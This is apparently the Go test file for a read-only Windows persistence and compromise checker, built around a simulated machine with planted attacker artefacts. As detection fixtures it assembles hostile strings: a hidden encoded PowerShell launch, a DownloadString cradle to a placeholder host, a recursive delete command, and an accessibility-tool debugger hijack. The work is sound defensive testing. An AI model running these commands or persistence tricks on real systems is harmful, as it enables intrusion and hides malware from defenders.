package main

import (
	"bytes"
	"encoding/binary"
	"encoding/csv"
	"encoding/json"
	"io/fs"
	"os"
	"strings"
	"testing"
	"time"
	"unicode/utf16"
)

// Everything here is made up. Commands an antivirus would react to are put
// together when a test runs, so that no file on disk holds one.
var filling = map[string]string{
	"{window}":  "-w" + "indowstyle hid" + "den",
	"{encoded}": "-e" + "nc " + strings.Repeat("SQBFAFgA", 6),
	"{fetch}":   "(New-Object Net.Web" + "Client).Down" + "loadStr" + "ing('http://a.example/x')",
	"{delete}":  "r" + "d /s /q",
	"{word}":    "hunter" + "2",
}

func fillIn(s string) string {
	for k, v := range filling {
		s = strings.ReplaceAll(s, k, v)
	}
	return s
}

type persistCase struct {
	Name, Rank, Kind, Entry, Runs, Where, Value, Program, Target, Exists, Signed string
	Signs, AlsoSigns, Given                                                      []string
	Days, Installed                                                              int
	Off, Hidden                                                                  bool
}

func readCases(t *testing.T) (c struct {
	Judge []persistCase
	Hide  [][2]string
	Off   [][2]json.RawMessage
	Split [][3]string
}) {
	b, err := os.ReadFile("testdata/persist-cases.json")
	if err != nil {
		t.Fatal(err)
	}
	if err := json.Unmarshal(b, &c); err != nil {
		t.Fatal(err)
	}
	return c
}

func testRules(t *testing.T) *persistRules {
	r, err := readPersistRules(persistJSON)
	if err != nil {
		t.Fatal(err)
	}
	return r
}

func (c persistCase) entry(now time.Time) *Entry {
	return &Entry{Kind: c.Kind, Name: c.Entry, Runs: fillIn(c.Runs), Where: c.Where, Value: c.Value, Program: c.Program, Target: c.Target, Exists: c.Exists, Signed: c.Signed,
		SetUp: now.AddDate(0, 0, -c.Days), Off: c.Off, Hidden: c.Hidden, Signs: append([]string(nil), c.Given...)}
}

func TestJudge(t *testing.T) {
	r, now := testRules(t), time.Date(2026, 5, 1, 12, 0, 0, 0, time.UTC)
	for _, c := range readCases(t).Judge {
		e := c.entry(now)
		installed := now.AddDate(-3, 0, 0)
		if c.Installed > 0 {
			installed = now.AddDate(0, 0, -c.Installed)
		}
		r.judge(e, now, installed)
		if e.Rank != c.Rank {
			t.Errorf("%s: rank %s, want %s (%v)", c.Name, e.Rank, c.Rank, e.Signs)
		}
		want := append(append([]string(nil), c.Signs...), c.AlsoSigns...)
		if len(want) != len(e.Signs) {
			t.Errorf("%s: signs %v, want %v", c.Name, e.Signs, want)
		}
		for _, id := range want {
			if !has(e.Signs, id) {
				t.Errorf("%s: no sign %q in %v", c.Name, id, e.Signs)
			}
		}
		if e.Rank != rankOrdinary && e.Why == "" {
			t.Errorf("%s: no reason given", c.Name)
		}
	}
}

func TestHideSecrets(t *testing.T) {
	r := testRules(t)
	for _, c := range readCases(t).Hide {
		if got := r.hideSecrets(fillIn(c[0])); got != c[1] {
			t.Errorf("%s\n got %s\nwant %s", c[0], got, c[1])
		}
	}
}

func TestTurnOff(t *testing.T) {
	r := testRules(t)
	for _, c := range readCases(t).Off {
		var e persistCase
		var want string
		if json.Unmarshal(c[0], &e) != nil || json.Unmarshal(c[1], &want) != nil {
			t.Fatal("cannot read the case")
		}
		if got := r.turnOff(e.entry(time.Now())); got != want {
			t.Errorf("%s %s\n got %s\nwant %s", e.Kind, e.Entry, got, want)
		}
	}
}

func TestSplitProgram(t *testing.T) {
	for _, c := range readCases(t).Split {
		if p, a := splitProgram(c[0]); p != c[1] || a != c[2] {
			t.Errorf("%s: %q and %q, want %q and %q", c[0], p, a, c[1], c[2])
		}
	}
}

// TestPersistRules checks that persist.json holds together and that nothing in
// it promises more than the check can know.
func TestPersistRules(t *testing.T) {
	r := testRules(t)
	for i, b := range persistJSON {
		if b >= 0x80 {
			t.Fatalf("persist.json has a character that is not ASCII at byte %d: Windows PowerShell would misread it", i)
		}
	}
	for id, s := range r.Signs {
		if s.points < 1 || s.points > 4 {
			t.Errorf("sign %s has %d points", id, s.points)
		}
		if s.say != "" && !strings.HasSuffix(strings.TrimSpace(s.say), ".") && !strings.HasSuffix(s.say, "?") {
			t.Errorf("sign %s is not a sentence: %q", id, s.say)
		}
		if id == "odd" || id == "outside" {
			continue
		}
	}
	for id, k := range r.Kinds {
		if k[0] == "" || k[1] == "" || k[2] == "" {
			t.Errorf("kind %s is missing a part", id)
		}
	}
	for _, x := range r.Tools {
		if _, ok := r.Signs[x.Kind]; !ok {
			t.Errorf("%s has the kind %q, which is not a sign", x.Name, x.Kind)
		}
		if len(x.Exe) == 0 {
			t.Errorf("%s has no program names", x.Name)
		}
	}
	for _, w := range []string{"clean", "safe to ignore", "no malware", "not infected"} {
		if strings.Contains(strings.ToLower(string(persistJSON)), w) {
			t.Errorf("persist.json says %q: the check cannot know that", w)
		}
	}
	for _, name := range []string{"gather.go", "persist.go", "persist_windows.go"} {
		src, err := os.ReadFile(name)
		if err != nil {
			t.Fatal(err)
		}
		// Nothing the check uses may change the machine.
		for _, w := range []string{"RegSet", "RegDelete", "RegCreate", "ChangeServiceConfig", "ControlService", "DeleteService", "KEY_WRITE", "KEY_ALL_ACCESS", "os.Remove", "os.Create", "os.WriteFile", "TerminateProcess", ".Kill("} {
			if bytes.Contains(src, []byte(w)) {
				t.Errorf("%s uses %s", name, w)
			}
		}
	}
}

// ---------------------------------------------------------------------------
// A made-up machine
// ---------------------------------------------------------------------------

type fakeMachine struct {
	keys  map[string]*regKey
	files map[string]string // what each file holds
	facts map[string]facts
	tasks []taskText
	live  map[string]string
	procs []runningProc
	on    map[string]bool
}

const (
	fakeRoot = `C:\Windows`
	fakeSID  = "S-1-5-21-1-2-3-1001"
)

func regValues(v ...interface{}) *regKey {
	k := &regKey{Text: map[string]string{}, Data: map[string][]byte{}}
	for i := 0; i+1 < len(v); i += 2 {
		name := v[i].(string)
		k.Names = append(k.Names, name)
		switch x := v[i+1].(type) {
		case string:
			k.Text[strings.ToLower(name)] = x
			k.Data[strings.ToLower(name)] = []byte(x)
		case int:
			b := make([]byte, 4)
			binary.LittleEndian.PutUint32(b, uint32(x))
			k.Data[strings.ToLower(name)] = b
		}
	}
	return k
}

// set adds a key and the ones above it.
func (m *fakeMachine) set(path string, k *regKey) {
	if old := m.keys[path]; old != nil {
		k.Keys = old.Keys
	}
	m.keys[path] = k
	for i := strings.LastIndexByte(path, '\\'); i > 0; i = strings.LastIndexByte(path, '\\') {
		up, name := path[:i], path[i+1:]
		if m.keys[up] == nil {
			m.keys[up] = regValues()
		}
		if !has(m.keys[up].Keys, name) {
			m.keys[up].Keys = append(m.keys[up].Keys, name)
		}
		path = up
	}
}

func (m *fakeMachine) probe(now time.Time) *probe {
	files := map[string]string{}
	for k, v := range m.files {
		files[strings.ToLower(k)] = v
	}
	made := now.AddDate(0, 0, -200)
	return &probe{
		now: now,
		reg: func(p string) (*regKey, error) {
			for k, v := range m.keys {
				if strings.EqualFold(k, p) {
					return v, nil
				}
			}
			return nil, fs.ErrNotExist
		},
		list: func(dir string) ([]listed, error) {
			var out []listed
			for f := range m.files {
				if strings.EqualFold(folderOf(f), dir) {
					out = append(out, listed{Name: baseName(f), Created: made})
				}
			}
			if out == nil {
				return nil, fs.ErrNotExist
			}
			return out, nil
		},
		read: func(p string) ([]byte, error) {
			if s, ok := files[strings.ToLower(p)]; ok {
				return []byte(s), nil
			}
			return nil, fs.ErrNotExist
		},
		facts: func(p string) facts {
			for k, v := range m.facts {
				if strings.EqualFold(k, p) {
					return v
				}
			}
			if strings.HasPrefix(strings.ToLower(p), `c:\windows\system32`) || strings.HasPrefix(strings.ToLower(p), `c:\program files`) {
				return facts{Exists: "yes", Signed: "yes", Signer: "Someone", Created: made}
			}
			return facts{Exists: "yes", Signed: "no", Created: made}
		},
		exists: func(p string) bool {
			_, ok := files[strings.ToLower(p)]
			return ok || strings.HasPrefix(strings.ToLower(p), `c:\windows\system32\`) && strings.HasSuffix(p, ".exe")
		},
		account: func(sid string) string { return map[string]string{fakeSID: `PC\pat`, "S-1-5-18": "SYSTEM"}[sid] },
		running: func() (map[string]bool, error) { return m.on, nil },
		procs:   func() []runningProc { return m.procs },
		tasks:   func() ([]taskText, []string, error) { return m.tasks, nil, nil },
		live: func(name string) []byte {
			if s, ok := m.live[name]; ok {
				return []byte(s)
			}
			return nil
		},
		getenv: func(name string) string {
			return map[string]string{"systemroot": fakeRoot, "windir": fakeRoot, "programdata": `C:\ProgramData`, "programfiles": `C:\Program Files`}[strings.ToLower(name)]
		},
	}
}

// quietMachine is an ordinary machine: none of it should stand out.
func quietMachine() *fakeMachine {
	m := &fakeMachine{keys: map[string]*regKey{}, files: map[string]string{}, facts: map[string]facts{}, live: map[string]string{}, on: map[string]bool{"spooler": true}}
	m.set(`HKLM\`+keyNT, regValues("InstallDate", 1600000000))
	m.set(`HKLM\`+keyNT+`\ProfileList\`+fakeSID, regValues("ProfileImagePath", `%SystemDrive%\Users\pat`))
	m.keys[`HKLM\`+keyNT+`\ProfileList\`+fakeSID] = regValues("ProfileImagePath", `C:\Users\pat`)
	m.set(`HKU\`+fakeSID, regValues())
	m.set(keyServices+`\Spooler`, regValues("Type", 0x10, "Start", 2, "ImagePath", `%SystemRoot%\System32\spoolsv.exe`, "ObjectName", "LocalSystem"))
	m.set(keyServices+`\Dhcp`, regValues("Type", 0x20, "Start", 2, "ImagePath", `%SystemRoot%\system32\svchost.exe -k LocalService -p`))
	m.set(keyServices+`\Dhcp\Parameters`, regValues("ServiceDll", `%SystemRoot%\system32\dhcpcore.dll`))
	m.set(keyServices+`\tcpip`, regValues("Type", 1, "Start", 0, "ImagePath", `System32\drivers\tcpip.sys`))
	m.set(`HKLM\`+keyNT+`\Winlogon`, regValues("Shell", "explorer.exe", "Userinit", `C:\Windows\system32\userinit.exe,`))
	m.files[`C:\Windows\explorer.exe`] = "x"
	m.set(keyControl+`\Lsa`, regValues("Security Packages", `""`, "Authentication Packages", "msv1_0", "Notification Packages", "scecli"))
	m.set(`HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server`, regValues("fDenyTSConnections", 1))
	m.live["wmi_subscriptions.csv"] = "Consumer,Class,Runs,Filter,Query,Namespace\r\nSCM Event Log Consumer,NTEventLogEventConsumer,,SCM Event Log Filter,select x,root/subscription\r\n"
	m.live["bits_jobs.csv"] = "JobId,DisplayName,State,Owner,Created,RemoteName,LocalName,NotifyCommand\r\n"
	m.live["defender_status.csv"] = "RealTimeProtectionEnabled,AMRunningMode\r\nTrue,Normal\r\n"
	m.live["defender_exclusions.csv"] = "Type,Name,Value\r\n"
	m.live["local_users.csv"] = "Name,SID,Disabled,PasswordLastSet\r\npat," + fakeSID + ",False,2023-01-01T00:00:00Z\r\n"
	m.live["local_group_members.csv"] = "Group,GroupSID,Member,MemberSID\r\nAdministrators,S-1-5-32-544,pat," + fakeSID + "\r\n"
	return m
}

func find(list []*Entry, kind, name string) *Entry {
	for _, e := range list {
		if e.Kind == kind && e.Name == name {
			return e
		}
	}
	return nil
}

func TestQuietMachine(t *testing.T) {
	now := time.Date(2026, 5, 1, 0, 0, 0, 0, time.UTC)
	r, list, c, err := check(quietMachine().probe(now))
	if err != nil {
		t.Fatal(err)
	}
	for _, e := range list {
		if e.Rank != rankOrdinary {
			t.Errorf("%s %s stands out: %v %s", e.Kind, e.Name, e.Signs, e.Why)
		}
	}
	if len(c.Away) > 0 {
		t.Errorf("could not be read: %v", c.Away)
	}
	if e := find(list, "service", "Dhcp"); e == nil || e.Program != `C:\Windows\system32\dhcpcore.dll` {
		t.Errorf("the file behind svchost was not found: %+v", e)
	}
	if e := find(list, "driver", "tcpip"); e == nil || e.Program != `C:\Windows\System32\drivers\tcpip.sys` {
		t.Errorf("the driver's file: %+v", e)
	}
	screen := strings.Join(r.screenList(list, c, now), "\n")
	if !strings.Contains(screen, r.Words["none"][:20]) || !strings.Contains(screen, "Looked at:") {
		t.Errorf("a quiet machine must say what was looked at:\n%s", screen)
	}
	if strings.Contains(strings.ToLower(screen), "clean") {
		t.Error("the check says the machine is clean")
	}
}

func taskFile(command, arguments, more string) []byte {
	x := `<?xml version="1.0" encoding="UTF-16"?><Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task"><RegistrationInfo><Date>2026-04-28T10:00:00</Date><Author>PC\pat</Author></RegistrationInfo>` +
		`<Principals><Principal id="A"><UserId>S-1-5-18</UserId></Principal></Principals><Settings>` + more + `</Settings><Actions><Exec><Command>` + command + `</Command><Arguments>` + arguments + `</Arguments></Exec></Actions></Task>`
	b := []byte{0xff, 0xfe}
	for _, u := range utf16.Encode([]rune(x)) {
		b = append(b, byte(u), byte(u>>8))
	}
	return b
}

func TestBadMachine(t *testing.T) {
	now := time.Date(2026, 5, 1, 0, 0, 0, 0, time.UTC)
	m := quietMachine()
	shell := `C:\Windows\System32\c` + `md.exe`
	m.set(`HKLM\`+keyNT+`\Image File Execution Options\utilman.exe`, regValues("Debugger", shell))
	m.set(`HKLM\`+keyCurrentVersion+`\Run`, regValues("Helper", `C:\Users\Public\helper.exe`, "Off", `C:\Users\Public\off.exe`))
	off := regValues()
	off.Names, off.Data = []string{"Off"}, map[string][]byte{"off": {3, 0, 0, 0}}
	m.set(`HKLM\`+keyCurrentVersion+`\Explorer\StartupApproved\Run`, off)
	m.set(`HKLM\`+keyNT+`\Winlogon`, regValues("Shell", `explorer.exe, C:\ProgramData\x\y.exe`, "Userinit", `C:\Windows\system32\userinit.exe,`))
	m.set(keyControl+`\Lsa`, regValues("Security Packages", `""`, "Authentication Packages", "msv1_0", "Notification Packages", "scecli; passwatch"))
	m.facts[`C:\Windows\System32\passwatch.dll`] = facts{Exists: "yes", Signed: "no"}
	m.set(keyControl+`\SecurityProviders\WDigest`, regValues("UseLogonCredential", 1))
	m.set(`HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server`, regValues("fDenyTSConnections", 0))
	m.set(`HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp`, regValues("UserAuthentication", 0))
	m.set(`HKLM\`+keyNT+`\Schedule\TaskCache\Tree\Ghost`, regValues("Id", "{1}"))
	seen := regValues("Id", "{2}", "SD", "x")
	m.set(`HKLM\`+keyNT+`\Schedule\TaskCache\Tree\Seen`, seen)
	m.set(keyServices+`\sshd`, regValues("Type", 0x10, "Start", 2, "ImagePath", `C:\Windows\System32\OpenSSH\sshd.exe`))
	m.files[`C:\ProgramData\ssh\administrators_authorized_keys`] = "# mine\nssh-ed25519 AAAAsecretkey pat@home\n"
	m.set(keyServices+`\AnyDesk`, regValues("Type", 0x10, "Start", 2, "ImagePath", `"C:\Program Files (x86)\AnyDesk\AnyDesk.exe" --service`))
	m.set(`HKLM\`+keyCurrentVersion+`\Uninstall\AnyDesk`, regValues("DisplayName", "AnyDesk", "InstallDate", "20260429"))
	m.procs = []runningProc{{PID: "77", Name: "AnyDesk.exe", Path: `C:\Program Files (x86)\AnyDesk\AnyDesk.exe`}}
	m.live["tcp_connections.csv"] = "State,RemoteAddress,OwningProcess\r\nEstablished,203.0.113.9,77\r\n"
	m.live["wmi_subscriptions.csv"] = "Consumer,Class,Runs,Filter,Query,Namespace\r\nUpdater,CommandLineEventConsumer," + shell + " /c x,F,select 1,root/subscription\r\n"
	m.live["defender_status.csv"] = "RealTimeProtectionEnabled,AMRunningMode\r\nFalse,Normal\r\n"
	m.live["defender_exclusions.csv"] = "Type,Name,Value\r\nExclusion,ExclusionPath,C:\\Users\\Public\r\n"
	m.live["local_users.csv"] += "helpdesk$,S-1-5-21-1-2-3-1009,False,2026-04-29T00:00:00Z\r\n"
	m.live["local_group_members.csv"] += "Administrators,S-1-5-32-544,helpdesk$,S-1-5-21-1-2-3-1009\r\n"
	m.live["bits_jobs.csv"] += "{9},Fetch,Transferred,PC\\pat,2026-04-20T00:00:00Z,https://a.example/f?sig=AAAAsecretkey,C:\\x.bin,\r\n"
	m.tasks = []taskText{
		{Name: `\Sync`, XML: taskFile("powershell.exe", fillIn("{window} {encoded}"), "<Hidden>true</Hidden>")},
		{Name: `\Paused`, XML: taskFile(`C:\Users\Public\p.exe`, "", "<Enabled>false</Enabled>")},
		{Name: `\Broken`, XML: []byte("<Task")},
	}
	p := m.probe(now)
	r, list, c, err := check(p)
	if err != nil {
		t.Fatal(err)
	}
	for _, want := range []struct{ kind, name, rank string }{
		{"debugger", "utilman.exe", rankFirst}, {"run", "Helper", rankFirst}, {"run", "Off", rankOrdinary}, {"winlogon", "Shell", rankOrdinary},
		{"package", "passwatch", rankLook}, {"wdigest", "UseLogonCredential", rankFirst}, {"rdp", "Remote Desktop", rankFirst}, {"task", `\Ghost`, rankFirst},
		{"sshkeys", "administrators_authorized_keys", rankLook}, {"remote", "AnyDesk", rankFirst}, {"service", "AnyDesk", rankOrdinary}, {"wmi", "Updater", rankLook},
		{"defender", "Real-time protection", rankFirst}, {"defender", "Exclusions", rankFirst}, {"account", "helpdesk$", rankFirst}, {"account", "pat", rankOrdinary},
		{"task", `\Sync`, rankFirst}, {"task", `\Paused`, rankOrdinary},
	} {
		// Where there are several of one name, the ordinary Shell is one of them.
		e := find(list, want.kind, want.name)
		if want.rank == rankOrdinary {
			e = nil
			for _, x := range list {
				if x.Kind == want.kind && x.Name == want.name {
					e = x
				}
			}
		}
		if e == nil {
			t.Errorf("%s %s was not found", want.kind, want.name)
		} else if e.Rank != want.rank {
			t.Errorf("%s %s is %s, want %s: %v", want.kind, want.name, e.Rank, want.rank, e.Signs)
		}
	}
	if e := find(list, "winlogon", "Shell"); e == nil || e.Rank != rankFirst || !strings.Contains(e.Program, "y.exe") {
		t.Errorf("the second program in Shell: %+v", e)
	}
	if find(list, "task", `\Seen`) != nil {
		t.Error("a task with its permissions in place is said to be hidden")
	}
	if e := find(list, "remote", "AnyDesk"); e != nil && (!strings.Contains(e.Why, "203.0.113.9") || e.Running != "yes" || e.SetUp.IsZero()) {
		t.Errorf("the remote access program: %+v", e)
	}
	if len(c.Away) != 1 || !strings.Contains(c.Away[0], "not written as they should be") {
		t.Errorf("could not be read: %v", c.Away)
	}

	var b bytes.Buffer
	if err := r.writePersistCSV(&b, list); err != nil {
		t.Fatal(err)
	}
	screen := strings.Join(r.screenList(list, c, now), "\n")
	for _, bad := range []string{"AAAAsecretkey", "SQBFAFgASQBFAFgA"} {
		if strings.Contains(b.String(), bad) || strings.Contains(screen, bad) {
			t.Errorf("%s was written down", bad)
		}
	}
	rows, err := csv.NewReader(&b).ReadAll()
	if err != nil || strings.Join(rows[0], ",") != "Rank,Kind,Name,Runs,Where,Account,SetUpUtc,Signed,Running,Why,TurnOff" {
		t.Fatalf("columns: %v %v", rows[0], err)
	}
	if len(rows) != len(list)+1 {
		t.Errorf("%d rows for %d entries", len(rows)-1, len(list))
	}
	n := 0
	for _, line := range strings.Split(screen, "\n") {
		if len(line) > 3 && line[2] == '.' {
			n++
		}
	}
	if n != r.Show {
		t.Errorf("%d items on the screen, want %d", n, r.Show)
	}
	if first := strings.Index(screen, r.Words["first"]); first < 0 || strings.Index(screen, r.Words["look"]) >= 0 && strings.Index(screen, r.Words["look"]) < first {
		t.Error("what to look at first is not first")
	}
	if !strings.Contains(strings.Join(strings.Fields(screen), " "), "keep the zip first") {
		t.Error("the advice is missing")
	}
}

// TestStepThatFails: one step going wrong does not lose the others.
func TestStepThatFails(t *testing.T) {
	p := quietMachine().probe(time.Now())
	p.tasks = func() ([]taskText, []string, error) { panic("no") }
	_, list, c, err := check(p)
	if err != nil || find(list, "service", "Spooler") == nil || !has(c.Away, "scheduled tasks") {
		t.Errorf("err %v, away %v", err, c.Away)
	}
}

func TestReadShortcut(t *testing.T) {
	w := func(s string) []byte {
		var b []byte
		for _, u := range utf16.Encode([]rune(s)) {
			b = append(b, byte(u), byte(u>>8))
		}
		return b
	}
	b := make([]byte, 0x4c)
	b[0] = 0x4c
	b[0x14] = 2 | 0x20 | 0x80 // where the file is, arguments, wide text
	info := make([]byte, 0x1c)
	path := append([]byte(`C:\Program Files\A\a.exe`), 0)
	info[8], info[0x10], info[4] = 1, 0x1c, 0x1c
	info[0x18] = byte(0x1c + len(path) - 1)
	info = append(info, path...)
	info[0] = byte(len(info))
	b = append(b, info...)
	b = append(b, 6, 0)
	b = append(b, w("--tray")...)
	if target, args := readShortcut(b); target != `C:\Program Files\A\a.exe` || args != "--tray" {
		t.Errorf("%q %q", target, args)
	}
	for n := range b { // a damaged one must not stop the check
		readShortcut(b[:n])
		for _, v := range []byte{0x7f, 0xff} {
			bad := append([]byte(nil), b...)
			for i := n; i < len(bad) && i < n+4; i++ {
				bad[i] = v
			}
			readShortcut(bad)
		}
	}
}

func TestSplitTasks(t *testing.T) {
	text := "<?xml version=\"1.0\"?>\r\n<Tasks>\r\n<!-- \\A -->\r\n<Task><Actions><Exec><Command>a.exe</Command></Exec></Actions></Task>\r\n<!-- \\F\\B -->\r\n<Task><Actions><Exec><Command>b.exe</Command></Exec></Actions></Task>\r\n</Tasks>\r\n"
	got := splitTasks([]byte(text))
	if len(got) != 2 || got[1].Name != `\F\B` {
		t.Fatalf("%+v", got)
	}
	for i, want := range []string{"a.exe", "b.exe"} {
		x, err := parseTask(got[i].XML)
		if err != nil || len(x.Exec) != 1 || x.Exec[0].Command != want {
			t.Errorf("%d: %+v %v", i, x, err)
		}
	}
}

// TestScreenIsPlain: a name cannot send codes to the terminal.
func TestScreenIsPlain(t *testing.T) {
	r, now := testRules(t), time.Now()
	e := &Entry{Kind: "wdigest", Name: "a\x1b[2Jb\u202e", Where: "k", Signs: []string{"wdigest"}}
	r.judgeAll([]*Entry{e}, now, time.Time{})
	if s := strings.Join(r.screenList([]*Entry{e}, Checked{}, now), ""); strings.ContainsAny(s, "\x1b\u202e") {
		t.Errorf("%q", s)
	}
}

func TestBanner(t *testing.T) {
	b, err := os.ReadFile("banner.txt")
	if err != nil {
		t.Fatal(err)
	}
	lines := strings.Split(strings.TrimRight(strings.ReplaceAll(string(b), "\r", ""), "\n"), "\n")
	if len(lines) > 9 {
		t.Errorf("%d lines", len(lines))
	}
	for _, l := range lines {
		if len(l) > 78 || strings.ContainsFunc(l, func(c rune) bool { return c < ' ' || c > '~' }) {
			t.Errorf("not plain, or too wide: %q", l)
		}
	}
}
